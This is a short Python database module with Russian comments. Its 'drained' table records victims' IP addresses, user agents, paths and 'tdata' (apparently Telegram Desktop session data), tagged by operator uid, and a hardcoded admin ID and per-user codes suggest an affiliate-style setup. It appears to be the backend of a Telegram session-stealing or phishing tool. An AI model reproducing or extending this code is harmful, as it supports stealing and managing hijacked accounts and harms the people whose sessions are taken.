# language: Python, file: db.py
import os, time, asyncpg

DB_URL = os.environ.get("DATABASE_URL", "sqlite:///vo1d.db") # Замени на свой Postgres
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))

async def get_db():
    url = DB_URL.replace("postgres://", "postgresql://")
    return await asyncpg.connect(url)

async def init():
    conn = await get_db()
    await conn.execute("""
        CREATE TABLE IF NOT EXISTS user_codes(
            code TEXT PRIMARY KEY,
            user_id BIGINT UNIQUE
        );
        CREATE TABLE IF NOT EXISTS drained(
            id SERIAL PRIMARY KEY, ts REAL,
            ip TEXT, ua TEXT, path TEXT, tdata TEXT, uid BIGINT
        );
    """)
    await conn.close()

# Функция для добавления tdata с привязкой к uid
async def add_drained(rec: dict):
    conn = await get_db()
    await conn.execute(
        "INSERT INTO drained(ts,ip,ua,path,tdata,uid) VALUES($1,$2,$3,$4,$5,$6)",
        rec["ts"], rec["ip"], rec["ua"], rec["path"], rec["tdata"], rec.get("uid"))
    await conn.close()

async def list_drained(uid: int = None, limit: int = 200) -> list[dict]:
    conn = await get_db()
    if uid:
        rows = await conn.fetch("SELECT id,ts,ip,ua,path,tdata FROM drained WHERE uid=$1 ORDER BY id DESC LIMIT $2", uid, limit)
    else:
        rows = await conn.fetch("SELECT id,ts,ip,ua,path,tdata FROM drained ORDER BY id DESC LIMIT $1", limit)
    await conn.close()
    return [{"id": r["id"], "ts": r["ts"], "ip": r["ip"], "ua": r["ua"], "path": r["path"], "tdata": r["tdata"]} for r in rows]
